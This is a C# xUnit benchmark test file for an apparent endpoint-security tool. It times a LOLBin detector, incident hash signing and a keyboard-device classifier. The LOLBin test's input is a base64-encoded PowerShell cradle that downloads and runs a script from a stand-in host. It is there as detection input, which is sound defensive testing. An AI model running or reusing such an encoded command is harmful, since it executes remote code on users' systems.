using System;
using System.Diagnostics;
using Xunit;
using Xunit.Abstractions;
using SysGuard.Backend.Controllers;
using SysGuard.Backend.Data.Entities;
using SysGuard.Backend.Services.Native;

namespace SysGuard.Tests
{
    [Trait("Category", "Benchmark")]
    public class BenchmarkTests
    {
        private readonly ITestOutputHelper _output;

        public BenchmarkTests(ITestOutputHelper output)
        {
            _output = output;
        }

        [Fact]
        public void Benchmark_LolBinInspector_LatencyAndThroughput()
        {
            string commandLine = "powershell.exe -ExecutionPolicy Bypass -NoProfile -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZQB4AGEAbQBwAGwAZQAuAGMAbwBtAC8AcAAuAHAAcwAxACcAKQA=";
            
            // Warmup
            for (int i = 0; i < 50; i++)
            {
                LolBinInspector.Inspect("powershell.exe", @"C:\Windows\System32\powershell.exe", commandLine);
            }

            const int iterations = 10000;
            var sw = Stopwatch.StartNew();
            for (int i = 0; i < iterations; i++)
            {
                LolBinInspector.Inspect("powershell.exe", @"C:\Windows\System32\powershell.exe", commandLine);
            }
            sw.Stop();

            double avgMicroseconds = (sw.Elapsed.TotalMilliseconds * 1000.0) / iterations;
            double opsPerSecond = iterations / sw.Elapsed.TotalSeconds;

            _output.WriteLine($"[BENCHMARK] LOLBin Detection Latency: {avgMicroseconds:F2} μs/op | Throughput: {opsPerSecond:N0} ops/sec");

            // Latency must be sub-millisecond (less than 1000 μs, typically ~5-20 μs)
            Assert.True(avgMicroseconds < 500.0, $"LOLBin inspection must be sub-millisecond, took {avgMicroseconds:F2} μs");
        }

        [Fact]
        public void Benchmark_IncidentCryptographicSignature_LatencyAndThroughput()
        {
            var incident = new IncidentRecord
            {
                Id = "BENCH_ALERT_01",
                Timestamp = DateTime.UtcNow,
                ProcessName = "powershell.exe",
                Pid = 4321,
                Sha256Hash = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
            };

            // Warmup
            for (int i = 0; i < 50; i++)
            {
                VaultController.ComputeIncidentSignature(incident, "GENESIS_BENCHMARK_PREVIOUS_HASH");
            }

            const int iterations = 20000;
            var sw = Stopwatch.StartNew();
            for (int i = 0; i < iterations; i++)
            {
                VaultController.ComputeIncidentSignature(incident, "GENESIS_BENCHMARK_PREVIOUS_HASH");
            }
            sw.Stop();

            double avgMicroseconds = (sw.Elapsed.TotalMilliseconds * 1000.0) / iterations;
            double opsPerSecond = iterations / sw.Elapsed.TotalSeconds;

            _output.WriteLine($"[BENCHMARK] Cryptographic Incident Hashing: {avgMicroseconds:F2} μs/op | Throughput: {opsPerSecond:N0} ops/sec");

            // SHA-256 computation must take less than 100 μs
            Assert.True(avgMicroseconds < 100.0, $"SHA-256 hashing must be ultra-fast, took {avgMicroseconds:F2} μs");
        }

        [Fact]
        public void Benchmark_PeripheralHardwareClassification_Latency()
        {
            string hwId = @"HID\VID_16C0&PID_0478\6&3B3A670&0&0000";

            // Warmup
            for (int i = 0; i < 50; i++)
            {
                Win32PeripheralApi.AnalyzeKeyboardDevice(hwId);
            }

            const int iterations = 50000;
            var sw = Stopwatch.StartNew();
            for (int i = 0; i < iterations; i++)
            {
                Win32PeripheralApi.AnalyzeKeyboardDevice(hwId);
            }
            sw.Stop();

            double avgMicroseconds = (sw.Elapsed.TotalMilliseconds * 1000.0) / iterations;
            double opsPerSecond = iterations / sw.Elapsed.TotalSeconds;

            _output.WriteLine($"[BENCHMARK] Peripheral Hardware Classification: {avgMicroseconds:F2} μs/op | Throughput: {opsPerSecond:N0} ops/sec");

            Assert.True(avgMicroseconds < 20.0, $"Peripheral classification must be near-zero overhead, took {avgMicroseconds:F2} μs");
        }
    }
}
